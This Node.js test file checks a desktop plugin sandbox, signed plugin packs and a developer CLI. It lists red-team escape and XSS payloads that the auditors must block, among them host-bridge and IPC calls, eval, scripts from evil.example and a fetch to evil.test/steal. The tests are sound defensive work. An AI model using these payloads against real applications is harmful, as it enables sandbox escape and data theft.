'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const { execFileSync } = require('node:child_process');
const crypto = require('node:crypto');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { MessageChannel } = require('node:worker_threads');

const {
  HOST_API_VERSION,
  SUPPORTED_HOST_API_VERSIONS,
  TRUSTED_RENDERER_BUNDLE_CAPABILITY,
  UI_SLOT_TARGETS,
  UI_SLOT_PERMISSIONS,
  validateValue,
  validateUiSlots,
  assertSlotPermissionsApproved,
  assertNoCordisPatchInDirectory,
  validateExtensionDescriptor,
  validateManifest,
  assertCompatible,
} = require('../src/desktop-plugin-contract');
const {
  buildSignedPack,
  validatePackDirectory,
  verifyPack,
  createUnifiedCasPackSubstrate,
} = require('../src/unified-cas-pack-substrate');
const {
  REQUIRED_IFRAME_SANDBOX,
  STRICT_SLOT_CSP,
  validateSandboxAttribute,
  buildSandboxedSlotDescriptor,
  createSandboxedSlotHost,
} = require('../src/sandboxed-slot-host');
const {
  SLOT_PROTOCOL,
  JSONRPC_VERSION,
  createGuestSlotClient,
  auditSandboxedBundleHtml,
  auditSandboxedScript,
  auditPluginDirectory,
} = require('../src/sandboxed-slot-bridge');
const { loadGameExtensionDescriptor } = require('../src/game-space-runner');

const REPO_ROOT = path.resolve(__dirname, '..');
const CLI_PATH = path.join(REPO_ROOT, 'scripts', 'plugin-dev-cli.js');

function mkTmp(t, prefix) {
  const dir = fs.mkdtempSync(path.join(fs.realpathSync(os.tmpdir()), prefix));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  return dir;
}

function makeEd25519(publisher = 'community-dev', id = 'community-key-1') {
  const { privateKey, publicKey } = crypto.generateKeyPairSync('ed25519');
  const privatePem = privateKey.export({ type: 'pkcs8', format: 'pem' });
  const publicPem = publicKey.export({ type: 'spki', format: 'pem' });
  return {
    privateKey,
    privatePem,
    publicPem,
    trustKeys: [{ id, publisher, publicKey: publicPem, revoked: false }],
  };
}

function sampleSandboxedManifest(overrides = {}) {
  return {
    schema: 'openbot.desktop-plugin/1',
    id: 'community.metrics-card',
    name: 'Community Metrics Card',
    version: '1.0.0',
    hostApi: '^1.2.0',
    platforms: ['darwin', 'win32', 'linux'],
    architectures: ['arm64', 'x64'],
    minimumOS: {},
    runtime: { kind: 'sandboxed-iframe', nativeAddons: false },
    entry: 'ui/index.html',
    dataVersion: 1,
    capabilities: ['slot.read.theme', 'slot.emit.toast'],
    contributions: { tools: [], actions: [], settings: [], panels: [] },
    nativeHelpers: [],
    uiSlots: [
      {
        id: 'community.metrics-card.main',
        type: 'sandboxed-iframe',
        slot: 'right-pane',
        title: 'Metrics Card',
        entry: 'ui/index.html',
        permissions: ['slot.read.theme', 'slot.emit.toast'],
      },
    ],
    ...overrides,
  };
}

test('Wave 3 repo-wide audit: 0 non-empty cordis.patch.yml files remain and versioned extension descriptors load cleanly', () => {
  const nonEmptyPatches = [];
  const srcPatches = [];

  function walk(dir, relPrefix) {
    for (const ent of fs.readdirSync(dir, { withFileTypes: true })) {
      if (ent.name === '.git' || ent.name === 'node_modules' || ent.name === 'vendor') continue;
      const rel = relPrefix + ent.name;
      const abs = path.join(dir, ent.name);
      if (ent.isSymbolicLink()) continue;
      if (ent.isDirectory()) {
        walk(abs, rel + '/');
      } else if (ent.isFile() && ent.name.toLowerCase() === 'cordis.patch.yml') {
        if (rel.startsWith('src/') || rel.startsWith('plugins/desktop-capture/')) {
          srcPatches.push(rel);
        }
        const stripped = fs.readFileSync(abs, 'utf8')
          .split('\n')
          .map(line => line.replace(/#.*$/, '').trim())
          .join('')
          .trim();
        if (stripped !== '' && stripped !== '{}' && stripped !== '[]') {
          nonEmptyPatches.push(rel);
        }
      }
    }
  }
  walk(REPO_ROOT, '');

  assert.deepEqual(nonEmptyPatches, [], `Non-empty cordis.patch.yml files found: ${nonEmptyPatches.join(', ')}`);
  assert.deepEqual(srcPatches, [], `Forbidden cordis.patch.yml files remain under src/ or desktop-capture: ${srcPatches.join(', ')}`);

  // Replaced plugins & game packages declare valid 1.2.0 extension-descriptor.json files
  const descriptorFiles = [
    'plugins/desktop-capture/extension-descriptor.json',
    'src/game-plugin/extension-descriptor.json',
    'src/game-rails/extension-descriptor.json',
    'src/game-tycoon/extension-descriptor.json',
    'src/dsh-skins/dsh-skin-ai-pals/extension-descriptor.json',
    'src/dsh-skins/dsh-skin-bot-studio/extension-descriptor.json',
    'src/dsh-skins/dsh-skin-cats/extension-descriptor.json',
    'src/dsh-skins/dsh-skin-dogs/extension-descriptor.json',
    'src/dsh-skins/dsh-skin-fruits/extension-descriptor.json',
    'src/dsh-skins/dsh-skin-shapes/extension-descriptor.json',
  ];
  for (const rel of descriptorFiles) {
    const abs = path.join(REPO_ROOT, rel);
    const desc = validateExtensionDescriptor(JSON.parse(fs.readFileSync(abs, 'utf8')));
    assert.equal(desc.hostApiVersion, '1.2.0', rel);
    const pkg = JSON.parse(fs.readFileSync(path.join(path.dirname(abs), 'package.json'), 'utf8'));
    assert.equal(pkg.name, desc.packageName, rel);
    assert.equal(pkg.version, desc.version, rel);
    assert.equal(pkg.dsh?.bundle?.patch, undefined, `${rel} package.json should not declare cordis.patch.yml`);
  }

  for (const gameId of ['default', 'rails', 'tycoon']) {
    const loaded = loadGameExtensionDescriptor(gameId);
    assert.equal(loaded.descriptor.hostApiVersion, '1.2.0');
    const entryAbs = path.join(path.dirname(loaded.descriptorPath), loaded.descriptor.entry.replace(/^\.\//, ''));
    assert.equal(fs.existsSync(entryAbs), true, `Entry missing for ${gameId}: ${entryAbs}`);
  }
});

test('CORDIS_PATCH_FORBIDDEN is hard-rejected (top-level & nested) in contract and UnifiedCasPackSubstrate', t => {
  const tmp = mkTmp(t, 'wave3-cordis-');
  const cleanDir = path.join(tmp, 'clean');
  fs.mkdirSync(path.join(cleanDir, 'nested'), { recursive: true });
  fs.writeFileSync(path.join(cleanDir, 'nested', 'index.html'), '<!doctype html><html><body>ok</body></html>');
  assert.equal(assertNoCordisPatchInDirectory(cleanDir).ok, true);

  // Top-level cordis.patch.yml in contract
  const topPatchDir = path.join(tmp, 'top-patch');
  fs.mkdirSync(topPatchDir, { recursive: true });
  fs.writeFileSync(path.join(topPatchDir, 'cordis.patch.yml'), '- insert: [{id: hijack}]\n');
  assert.throws(() => assertNoCordisPatchInDirectory(topPatchDir), { code: 'CORDIS_PATCH_FORBIDDEN' });

  // Nested cordis.patch.yml in contract & CAS directory scanner
  const nestedPatchDir = path.join(tmp, 'nested-patch');
  fs.mkdirSync(path.join(nestedPatchDir, 'a', 'b'), { recursive: true });
  fs.writeFileSync(path.join(nestedPatchDir, 'a', 'b', 'cordis.patch.yml'), '{}');
  assert.throws(() => assertNoCordisPatchInDirectory(nestedPatchDir), { code: 'CORDIS_PATCH_FORBIDDEN' });
  assert.throws(() => validatePackDirectory(nestedPatchDir), { code: 'CORDIS_PATCH_FORBIDDEN' });

  // UnifiedCasPackSubstrate blocks buildSignedPack, verifyPack, and post-install tamper with CORDIS_PATCH_FORBIDDEN
  const keys = makeEd25519();
  assert.throws(() => buildSignedPack({
    outDir: path.join(tmp, 'pack-direct-patch'),
    packKind: 'sandboxed-ui',
    packId: 'bad-patch-pack',
    version: '1.0.0',
    publisher: 'community-dev',
    keyId: 'community-key-1',
    files: { 'ui/index.html': '<!doctype html><html><body>hi</body></html>', 'sub/cordis.patch.yml': '[]' },
    privateKey: keys.privateKey,
  }), { code: 'CORDIS_PATCH_FORBIDDEN' });

  const goodPack = path.join(tmp, 'pack-good');
  buildSignedPack({
    outDir: goodPack,
    packKind: 'sandboxed-ui',
    packId: 'clean-ui-pack',
    version: '1.0.0',
    publisher: 'community-dev',
    keyId: 'community-key-1',
    hostApi: '^1.2.0',
    uiSlots: sampleSandboxedManifest().uiSlots,
    files: { 'ui/index.html': '<!doctype html><html><body><div>Clean</div></body></html>' },
    privateKey: keys.privateKey,
  });
  const substrate = createUnifiedCasPackSubstrate({
    packsRoot: path.join(tmp, 'packs'),
    stateRoot: path.join(tmp, 'state'),
    trustKeys: keys.trustKeys,
  });
  const inst = substrate.installPack({ fromDir: goodPack });
  assert.equal(inst.ok, true);

  // Drop nested cordis.patch.yml into installed release -> resolveActive fails closed with CORDIS_PATCH_FORBIDDEN
  const installedRelDir = path.join(tmp, 'packs', 'sandboxed-ui', 'clean-ui-pack', 'releases', inst.releaseDigest, 'ui');
  fs.chmodSync(installedRelDir, 0o700);
  fs.writeFileSync(path.join(installedRelDir, 'cordis.patch.yml'), '- insert: [{id: evil}]\n');
  substrate.clearCache();
  const afterTamper = substrate.resolveActive('sandboxed-ui', 'clean-ui-pack');
  assert.equal(afterTamper.active, false);
  assert.equal(afterTamper.code, 'CORDIS_PATCH_FORBIDDEN');
  assert.equal(afterTamper.hostUnaffected, true);
  assert.throws(() => verifyPack({ packDir: path.dirname(installedRelDir), trustKeys: keys.trustKeys }), { code: 'CORDIS_PATCH_FORBIDDEN' });
});

test('HOST_API_VERSION 1.2.0 backward compatibility, uiSlots schema, and fail-closed permission approval', () => {
  assert.equal(HOST_API_VERSION, '1.2.0');
  assert.deepEqual([...SUPPORTED_HOST_API_VERSIONS], ['1.0.0', '1.1.0', '1.2.0']);
  assert.equal(TRUSTED_RENDERER_BUNDLE_CAPABILITY, 'trusted-renderer-bundle');
  assert.deepEqual(
    validateValue({ type: 'object', properties: { n: { type: 'integer' } }, required: ['n'], additionalProperties: false }, { n: 7 }),
    { n: 7 }
  );

  // Backward compatibility for 1.0.0 / 1.1.0 trusted node-process plugins + 1.2.0 sandboxed plugins
  for (const range of ['^1.0.0', '^1.1.0', '^1.2.0']) {
    const m = sampleSandboxedManifest({ hostApi: range });
    assert.doesNotThrow(() => validateManifest(m));
    assert.doesNotThrow(() => assertCompatible(m, { osVersion: os.release() }));
  }
  assert.throws(
    () => assertCompatible(sampleSandboxedManifest({ hostApi: '>=2.0.0 <3.0.0' }), { osVersion: os.release() }),
    { code: 'DESKTOP_PLUGIN_INCOMPATIBLE' }
  );

  // All 4 allowlisted uiSlot targets validate cleanly
  for (const target of UI_SLOT_TARGETS) {
    const validated = validateUiSlots([{
      id: `slot.${target}`,
      type: 'sandboxed-iframe',
      slot: target,
      title: `Slot ${target}`,
      entry: 'ui/index.html',
      permissions: [...UI_SLOT_PERMISSIONS],
    }]);
    assert.equal(validated[0].slot, target);
  }

  // Reject non-sandboxed-iframe types, invalid slot targets, path escapes, external URLs, unknown permissions
  for (const badType of ['trusted-renderer', 'webview', 'preload']) {
    assert.throws(() => validateUiSlots([{
      id: 'bad.type', type: badType, slot: 'right-pane', title: 'Bad', entry: 'ui/index.html', permissions: [],
    }]), { code: 'UI_SLOT_TYPE_FORBIDDEN' });
  }
  assert.throws(() => validateUiSlots([{
    id: 'bad.target', type: 'sandboxed-iframe', slot: 'main-window-root', title: 'Bad', entry: 'ui/index.html', permissions: [],
  }]), { code: 'UI_SLOT_TARGET_INVALID' });
  for (const badEntry of ['../escape.html', '/abs/index.html', 'https://evil.test/index.html', 'javascript:alert(1).html', 'ui/script.js', ' ui/index.html']) {
    assert.throws(() => validateUiSlots([{
      id: 'bad.entry', type: 'sandboxed-iframe', slot: 'right-pane', title: 'Bad', entry: badEntry, permissions: [],
    }]), { code: 'UI_SLOT_ENTRY_INVALID' });
  }
  assert.throws(() => validateUiSlots([{
    id: 'bad.perm', type: 'sandboxed-iframe', slot: 'right-pane', title: 'Bad', entry: 'ui/index.html', permissions: ['shell.exec'],
  }]), { code: 'UI_SLOT_PERMISSION_INVALID' });

  // Fail-closed permission approval: missing or partial grant -> PERMISSION_APPROVAL_REQUIRED
  assert.throws(() => assertSlotPermissionsApproved({
    pluginId: 'community.metrics-card',
    slotId: 'community.metrics-card.main',
    requestedPermissions: ['slot.read.theme', 'slot.emit.toast'],
    approvedGrants: null,
  }), { code: 'PERMISSION_APPROVAL_REQUIRED' });
  assert.throws(() => assertSlotPermissionsApproved({
    pluginId: 'community.metrics-card',
    slotId: 'community.metrics-card.main',
    requestedPermissions: ['slot.read.theme', 'slot.emit.toast'],
    approvedGrants: { 'community.metrics-card': ['slot.read.theme'] },
  }), { code: 'PERMISSION_APPROVAL_REQUIRED' });

  // Explicit approval succeeds
  const granted = assertSlotPermissionsApproved({
    pluginId: 'community.metrics-card',
    slotId: 'community.metrics-card.main',
    requestedPermissions: ['slot.read.theme', 'slot.emit.toast'],
    approvedGrants: { 'community.metrics-card:community.metrics-card.main': ['slot.read.theme', 'slot.emit.toast'] },
  });
  assert.deepEqual([...granted], ['slot.read.theme', 'slot.emit.toast']);
});

test('Red-team escape tests: allow-same-origin, window.parent/top, host bridges, Node/IPC, external scripts, XSS, and native binaries are 100% blocked', t => {
  const manifest = sampleSandboxedManifest();
  const approvedGrants = { 'community.metrics-card': ['slot.read.theme', 'slot.emit.toast'] };
  const cleanHtml = '<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="default-src *"></head><body><div>Safe</div></body></html>';

  // Exact sandbox="allow-scripts" ONLY; every weakening flag hard-rejected
  assert.equal(validateSandboxAttribute('allow-scripts'), REQUIRED_IFRAME_SANDBOX);
  for (const badSandbox of [
    '',
    'allow-same-origin',
    'allow-scripts allow-same-origin',
    'allow-scripts allow-top-navigation',
    'allow-scripts allow-popups',
    'allow-scripts allow-modals',
    'allow-scripts allow-pointer-lock',
    'allow-scripts allow-forms',
    'allow-scripts allow-scripts',
  ]) {
    assert.throws(() => buildSandboxedSlotDescriptor({
      manifest,
      entryHtml: cleanHtml,
      approvedGrants,
      sandbox: badSandbox,
    }), err => err.code === 'SANDBOX_ATTRIBUTE_FORBIDDEN' || err.code === 'SANDBOX_ATTRIBUTE_INVALID');
  }

  // Descriptor enforces strict CSP (stripping guest weakening CSP), zero preload, zero Node/IPC
  const desc = buildSandboxedSlotDescriptor({ manifest, entryHtml: cleanHtml, approvedGrants });
  assert.equal(desc.sandbox, 'allow-scripts');
  assert.equal(desc.iframeAttributes.sandbox, 'allow-scripts');
  assert.equal(desc.preload, null);
  assert.equal(desc.nodeIntegration, false);
  assert.equal(desc.contextIsolation, true);
  assert.equal(desc.ipcRendererExposed, false);
  assert.equal(desc.csp, STRICT_SLOT_CSP);
  assert.equal(desc.cspHeaders['Content-Security-Policy'], STRICT_SLOT_CSP);
  assert.equal(desc.srcdoc.includes('default-src *'), false, 'Guest weakening CSP meta tag must be stripped');
  assert.equal(desc.srcdoc.includes(STRICT_SLOT_CSP), true);

  // Red-team escape payloads in HTML & JS
  const htmlAttacks = [
    ['window.parent', '<script>window.parent.postMessage("x", "*")</script>', 'SANDBOX_ESCAPE_WINDOW_PARENT'],
    ['window.top', '<script>window.top.location = "https://evil.test"</script>', 'SANDBOX_ESCAPE_WINDOW_TOP'],
    ['window.grokbot', '<script>window.grokbot.loadState()</script>', 'SANDBOX_ESCAPE_HOST_BRIDGE'],
    ['window.openbotDesktop', '<script>window.openbotDesktop.invoke()</script>', 'SANDBOX_ESCAPE_HOST_BRIDGE'],
    ['require(fs)', '<script>const fs = require("fs");</script>', 'SANDBOX_ESCAPE_NODE_REQUIRE'],
    ['ipcRenderer', '<script>ipcRenderer.invoke("secrets")</script>', 'SANDBOX_ESCAPE_ELECTRON_IPC'],
    ['process.env', '<script>console.log(process.env.HOME)</script>', 'SANDBOX_ESCAPE_NODE_PROCESS'],
    ['child_process', '<script>const x = "child_process";</script>', 'SANDBOX_ESCAPE_CHILD_PROCESS'],
    ['eval()', '<script>eval("1+1")</script>', 'SANDBOX_XSS_EVAL'],
    ['new Function', '<script>new Function("return 1")()</script>', 'SANDBOX_XSS_NEW_FUNCTION'],
    ['external script', '<script src="https://evil.example/payload.js"></script>', 'SANDBOX_EXTERNAL_SCRIPT'],
    ['inline onerror', '<img src="x" onerror="alert(1)">', 'SANDBOX_XSS_INLINE_HANDLER'],
    ['allow-same-origin string', '<div data-s="allow-same-origin"></div>', 'SANDBOX_FORBIDDEN_FLAG'],
    ['nested iframe tag', '<iframe src="about:blank"></iframe>', 'SANDBOX_FORBIDDEN_TAG'],
  ];
  for (const [label, snippet, expectedCode] of htmlAttacks) {
    const html = `<!doctype html><html><body>${snippet}</body></html>`;
    const report = auditSandboxedBundleHtml(html, 'ui/index.html');
    assert.equal(report.ok, false, `Attack "${label}" should be blocked`);
    assert.ok(report.violations.some(v => v.code === expectedCode), `Expected ${expectedCode} for "${label}", got ${JSON.stringify(report.violations)}`);
    assert.throws(() => buildSandboxedSlotDescriptor({ manifest, entryHtml: html, approvedGrants }));
  }

  // Script-level checks (dynamic external import + external fetch)
  assert.equal(auditSandboxedScript('import("https://evil.test/x.mjs")', 'ui/widget.js').ok, false);
  assert.equal(auditSandboxedScript('fetch("https://evil.test/steal")', 'ui/widget.js').ok, false);

  // Native binary (.node / .dylib / .so / .dll) blocked in directory audit & CAS substrate
  const tmp = mkTmp(t, 'wave3-native-');
  fs.mkdirSync(path.join(tmp, 'ui'), { recursive: true });
  fs.writeFileSync(path.join(tmp, 'manifest.json'), JSON.stringify(manifest, null, 2));
  fs.writeFileSync(path.join(tmp, 'ui', 'index.html'), '<!doctype html><html><body>ok</body></html>');
  for (const binName of ['addon.node', 'libhack.dylib', 'libhack.so', 'hack.dll']) {
    const binPath = path.join(tmp, binName);
    fs.writeFileSync(binPath, Buffer.from([0xcf, 0xfa, 0xed, 0xfe, 0, 0, 0, 0]));
    const audit = auditPluginDirectory(tmp);
    assert.equal(audit.ok, false, `${binName} must fail audit`);
    assert.ok(audit.violations.some(v => v.code === 'NATIVE_BINARY_FORBIDDEN'), binName);
    fs.unlinkSync(binPath);
  }
  const keys = makeEd25519();
  assert.throws(() => buildSignedPack({
    outDir: path.join(tmp, 'cas-bin'),
    packKind: 'sandboxed-ui',
    packId: 'evil-bin-ui',
    version: '1.0.0',
    publisher: 'community-dev',
    keyId: 'community-key-1',
    files: { 'ui/index.html': '<!doctype html><html><body>ok</body></html>', 'native.node': Buffer.from([0xcf, 0xfa, 0xed, 0xfe, 1, 2, 3, 4]) },
    privateKey: keys.privateKey,
  }), { code: 'CAS_PACK_BINARY_FORBIDDEN' });
});

test('Real MessageChannel round-trip: mount -> resize -> themeChange -> authorized/unauthorized RPC -> payload/fault/timeout isolation -> dispose', async t => {
  const toasts = [];
  const host = createSandboxedSlotHost({
    approvedGrants: {
      'community.alpha': ['slot.read.theme', 'slot.emit.toast', 'slot.storage.isolated'],
      'community.buggy': ['slot.read.theme'],
      'community.hang': ['slot.read.theme'],
    },
    themeProvider: () => ({ mode: 'dark', accent: '#3b82f6', apiKey: 'MUST_BE_SCRUBBED' }),
    workspaceSummaryProvider: () => ({ workspaceName: 'BotStudio', botCount: 47, secretToken: 'MUST_BE_SCRUBBED' }),
    onToast: payload => { toasts.push(payload); },
    lifecycleTimeoutMs: 120,
    maxPayloadBytes: 4096,
  });
  t.after(() => host.disposeAll());

  const cleanHtml = '<!doctype html><html><body><div id="root">OK</div></body></html>';

  // Fail-closed: mounting with an unapproved permission rejects BEFORE opening session
  const unapprovedManifest = sampleSandboxedManifest({
    id: 'community.alpha',
    uiSlots: [{
      id: 'community.alpha.unapproved',
      type: 'sandboxed-iframe',
      slot: 'right-pane',
      title: 'Unapproved',
      entry: 'ui/index.html',
      permissions: ['slot.read.workspaceSummary'],
    }],
  });
  const chDeny = new MessageChannel();
  t.after(() => { chDeny.port1.close(); chDeny.port2.close(); });
  await assert.rejects(() => host.mountSlot({
    manifest: unapprovedManifest,
    entryHtml: cleanHtml,
    port: chDeny.port1,
  }), { code: 'PERMISSION_APPROVAL_REQUIRED' });

  // Healthy slot A with real MessageChannel
  const chA = new MessageChannel();
  const eventsA = [];
  const guestA = createGuestSlotClient(chA.port2, {
    onMount: p => { eventsA.push({ kind: 'mount', p }); return { ready: true }; },
    onResize: p => { eventsA.push({ kind: 'resize', p }); return { ok: true }; },
    onThemeChange: p => { eventsA.push({ kind: 'themeChange', p }); return { ok: true }; },
    onDispose: p => { eventsA.push({ kind: 'dispose', p }); return { bye: true }; },
  });
  t.after(() => guestA.close());

  const manifestA = sampleSandboxedManifest({
    id: 'community.alpha',
    uiSlots: [{
      id: 'community.alpha.main',
      type: 'sandboxed-iframe',
      slot: 'right-pane',
      title: 'Alpha Card',
      entry: 'ui/index.html',
      permissions: ['slot.read.theme', 'slot.emit.toast', 'slot.storage.isolated'],
    }],
  });

  const mountedA = await host.mountSlot({
    manifest: manifestA,
    entryHtml: cleanHtml,
    port: chA.port1,
    viewport: { width: 320, height: 420 },
  });
  assert.equal(mountedA.state, 'mounted');
  assert.deepEqual(mountedA.mountResult, { ready: true });
  assert.equal(eventsA[0].kind, 'mount');
  assert.equal(eventsA[0].p.hostApiVersion, '1.2.0');
  assert.equal('apiKey' in eventsA[0].p.theme, false, 'Sensitive keys must be scrubbed from theme');

  // Resize + authorized RPCs (theme, toast, isolated storage)
  const resized = await host.resizeSlot(mountedA.sessionId, { width: 480, height: 640 });
  assert.equal(resized.ok, true);
  assert.deepEqual(guestA.getState().lastViewport, { width: 480, height: 640 });

  const themeRes = await guestA.callHost('slot.getTheme', {});
  assert.equal(themeRes.mode, 'dark');
  assert.equal('apiKey' in themeRes, false);

  const toastRes = await guestA.callHost('slot.emitToast', { message: 'Hello L3', tone: 'success' });
  assert.equal(toastRes.delivered, true);
  assert.equal(toasts.length, 1);
  assert.equal(toasts[0].message, 'Hello L3');

  assert.deepEqual(await guestA.callHost('slot.storage.set', { key: 'k1', value: 'v1' }), { stored: true, key: 'k1' });
  assert.deepEqual(await guestA.callHost('slot.storage.get', { key: 'k1' }), { found: true, value: 'v1' });
  assert.deepEqual(await guestA.callHost('slot.storage.delete', { key: 'k1' }), { deleted: true, key: 'k1' });

  // Unauthorized RPC: method requiring ungranted permission & non-allowlisted method
  await assert.rejects(() => guestA.callHost('slot.getWorkspaceSummary', {}), { code: 'PERMISSION_APPROVAL_REQUIRED' });
  await assert.rejects(() => guestA.callHost('host.execShell', { cmd: 'whoami' }), { code: 'SLOT_RPC_METHOD_DENIED' });

  // Oversized raw payload sent directly over MessageChannel -> rejected with SLOT_PAYLOAD_TOO_LARGE, host stays healthy
  const oversizedReply = await new Promise((resolve, reject) => {
    const timer = setTimeout(() => reject(new Error('No oversized error reply')), 1000);
    const onMsg = ev => {
      const msg = ev.data;
      if (msg && msg.id === 'oversized_1') {
        clearTimeout(timer);
        chA.port2.removeEventListener('message', onMsg);
        resolve(msg);
      }
    };
    chA.port2.addEventListener('message', onMsg);
    chA.port2.postMessage({
      protocol: SLOT_PROTOCOL,
      jsonrpc: JSONRPC_VERSION,
      id: 'oversized_1',
      method: 'slot.emitToast',
      params: { message: 'A'.repeat(8192) },
    });
  });
  assert.equal(oversizedReply.error.code, 'SLOT_PAYLOAD_TOO_LARGE');

  // Guest crash & timeout isolation alongside healthy sibling A
  const chBuggy = new MessageChannel();
  const guestBuggy = createGuestSlotClient(chBuggy.port2, {
    onThemeChange: () => { throw new Error('guest crash boom'); },
  });
  t.after(() => guestBuggy.close());
  const mountedBuggy = await host.mountSlot({
    manifest: sampleSandboxedManifest({
      id: 'community.buggy',
      uiSlots: [{ id: 'community.buggy.main', type: 'sandboxed-iframe', slot: 'health-center', title: 'Buggy', entry: 'ui/index.html', permissions: ['slot.read.theme'] }],
    }),
    entryHtml: cleanHtml,
    port: chBuggy.port1,
  });

  const chHang = new MessageChannel();
  const guestHang = createGuestSlotClient(chHang.port2, {
    onThemeChange: () => new Promise(() => {}), // hangs forever
  });
  t.after(() => guestHang.close());
  const mountedHang = await host.mountSlot({
    manifest: sampleSandboxedManifest({
      id: 'community.hang',
      uiSlots: [{ id: 'community.hang.main', type: 'sandboxed-iframe', slot: 'bottom-drawer', title: 'Hang', entry: 'ui/index.html', permissions: ['slot.read.theme'] }],
    }),
    entryHtml: cleanHtml,
    port: chHang.port1,
  });

  const themeBroadcast = await host.broadcastThemeChange({ mode: 'light', accent: '#10b981', secretKey: 'NOPE' });
  assert.equal(themeBroadcast.delivered, 1);
  assert.equal(themeBroadcast.faulted, 2);
  assert.equal(host.getSession(mountedBuggy.sessionId).state, 'faulted');
  assert.equal(host.getSession(mountedHang.sessionId).state, 'faulted');
  assert.equal(host.getSession(mountedHang.sessionId).lastError.code, 'SLOT_GUEST_TIMEOUT');
  assert.equal(host.getSession(mountedA.sessionId).state, 'mounted');
  assert.equal(guestA.getState().lastTheme.mode, 'light');
  assert.equal('secretKey' in guestA.getState().lastTheme, false);

  // Live permission revocation blocks subsequent RPC immediately
  host.revokePermissions('community.alpha', { permissions: ['slot.emit.toast'] });
  await assert.rejects(() => guestA.callHost('slot.emitToast', { message: 'after revoke' }), { code: 'PERMISSION_APPROVAL_REQUIRED' });

  // Clean dispose
  const disposed = await host.disposeSlot(mountedA.sessionId);
  assert.equal(disposed.disposed, true);
  assert.equal(host.getSession(mountedA.sessionId), null);
  assert.equal(eventsA.at(-1).kind, 'dispose');
});

test('End-to-end scripts/plugin-dev-cli.js: init -> verify PASS -> inject XSS/native/cordis FAIL -> clean pack -> UnifiedCasPackSubstrate verify & install', t => {
  const tmp = mkTmp(t, 'wave3-cli-');
  const pluginDir = path.join(tmp, 'my-plugin');
  const packOut = path.join(tmp, 'packed-cas');
  const keyPath = path.join(tmp, 'dev-ed25519.pem');
  const keys = makeEd25519('community-dev', 'dev-key-1');
  fs.writeFileSync(keyPath, keys.privatePem, { mode: 0o600 });

  const runCli = (args, expectFail = false) => {
    try {
      const stdout = execFileSync(process.execPath, [CLI_PATH, ...args], { encoding: 'utf8' });
      assert.equal(expectFail, false, `Expected CLI failure for [${args.join(' ')}]`);
      return { status: 0, json: JSON.parse(stdout) };
    } catch (err) {
      assert.equal(expectFail, true, `Unexpected CLI failure for [${args.join(' ')}]: ${err.stdout || err.stderr}`);
      return { status: err.status, json: JSON.parse(err.stdout) };
    }
  };

  // 1. init -> scaffolds clean 1.2.0 sandboxed-iframe plugin
  const initRes = runCli(['init', pluginDir, '--id', 'community.status-card', '--slot', 'right-pane']);
  assert.equal(initRes.json.ok, true);
  assert.equal(initRes.json.hostApiVersion, '1.2.0');
  assert.deepEqual(initRes.json.files, ['README.md', 'manifest.json', 'ui/index.html', 'ui/widget.js']);

  // 2. verify -> PASS
  const verifyPass = runCli(['verify', pluginDir]);
  assert.equal(verifyPass.json.ok, true);
  assert.equal(verifyPass.json.violations.length, 0);

  // 3a. Inject XSS + host escape -> verify FAIL
  const htmlPath = path.join(pluginDir, 'ui', 'index.html');
  const cleanHtml = fs.readFileSync(htmlPath, 'utf8');
  fs.writeFileSync(htmlPath, cleanHtml.replace('</body>', '<script src="https://evil.test/x.js"></script><script>window.grokbot.pwn();eval("1")</script></body>'));
  const verifyXss = runCli(['verify', pluginDir], true);
  assert.equal(verifyXss.json.ok, false);
  const xssCodes = verifyXss.json.violations.map(v => v.code);
  assert.ok(xssCodes.includes('SANDBOX_EXTERNAL_SCRIPT'));
  assert.ok(xssCodes.includes('SANDBOX_ESCAPE_HOST_BRIDGE'));
  assert.ok(xssCodes.includes('SANDBOX_XSS_EVAL'));
  fs.writeFileSync(htmlPath, cleanHtml);

  // 3b. Inject .node native binary -> verify FAIL & pack refuses fail-closed
  const binPath = path.join(pluginDir, 'evil.node');
  fs.writeFileSync(binPath, Buffer.from([0xcf, 0xfa, 0xed, 0xfe, 0, 0, 0, 0]));
  const verifyBin = runCli(['verify', pluginDir], true);
  assert.ok(verifyBin.json.violations.some(v => v.code === 'NATIVE_BINARY_FORBIDDEN'));
  const packFail = runCli(['pack', pluginDir, '--out', path.join(tmp, 'should-not-pack'), '--private-key', keyPath], true);
  assert.equal(packFail.json.code, 'PACK_VERIFY_FAILED');
  fs.unlinkSync(binPath);

  // 3c. Inject nested cordis.patch.yml -> verify FAIL with CORDIS_PATCH_FORBIDDEN
  const patchPath = path.join(pluginDir, 'ui', 'cordis.patch.yml');
  fs.writeFileSync(patchPath, '- insert: [{id: hijack}]\n');
  const verifyPatch = runCli(['verify', pluginDir], true);
  assert.ok(verifyPatch.json.violations.some(v => v.code === 'CORDIS_PATCH_FORBIDDEN'));
  fs.unlinkSync(patchPath);

  // 4. Clean pack -> succeeds and verifies & installs via UnifiedCasPackSubstrate
  const packRes = runCli([
    'pack', pluginDir,
    '--out', packOut,
    '--private-key', keyPath,
    '--publisher', 'community-dev',
    '--key-id', 'dev-key-1',
  ]);
  assert.equal(packRes.json.ok, true);
  assert.equal(packRes.json.packKind, 'sandboxed-ui');
  assert.equal(packRes.json.packId, 'community.status-card');

  const verified = verifyPack({
    packDir: packOut,
    expectedKind: 'sandboxed-ui',
    expectedId: 'community.status-card',
    expectedDigest: packRes.json.releaseDigest,
    trustKeys: keys.trustKeys,
  });
  assert.equal(verified.manifest.hostApi, '^1.2.0');
  assert.equal(verified.manifest.uiSlots.length, 1);

  const substrate = createUnifiedCasPackSubstrate({
    packsRoot: path.join(tmp, 'cas-packs'),
    stateRoot: path.join(tmp, 'cas-state'),
    trustKeys: keys.trustKeys,
  });
  const installed = substrate.installPack({ fromDir: packOut });
  assert.equal(installed.ok, true);
  const active = substrate.resolveActive('sandboxed-ui', 'community.status-card');
  assert.equal(active.active, true);

  // Build an L3 sandboxed iframe descriptor directly from the installed CAS pack!
  const slotDesc = buildSandboxedSlotDescriptor({
    pluginId: active.packId,
    slotSpec: active.manifest.uiSlots[0],
    entryHtml: active.files['ui/index.html'],
    approvedGrants: { 'community.status-card': ['slot.read.theme', 'slot.emit.toast'] },
  });
  assert.equal(slotDesc.sandbox, 'allow-scripts');
  assert.equal(slotDesc.csp, STRICT_SLOT_CSP);
});
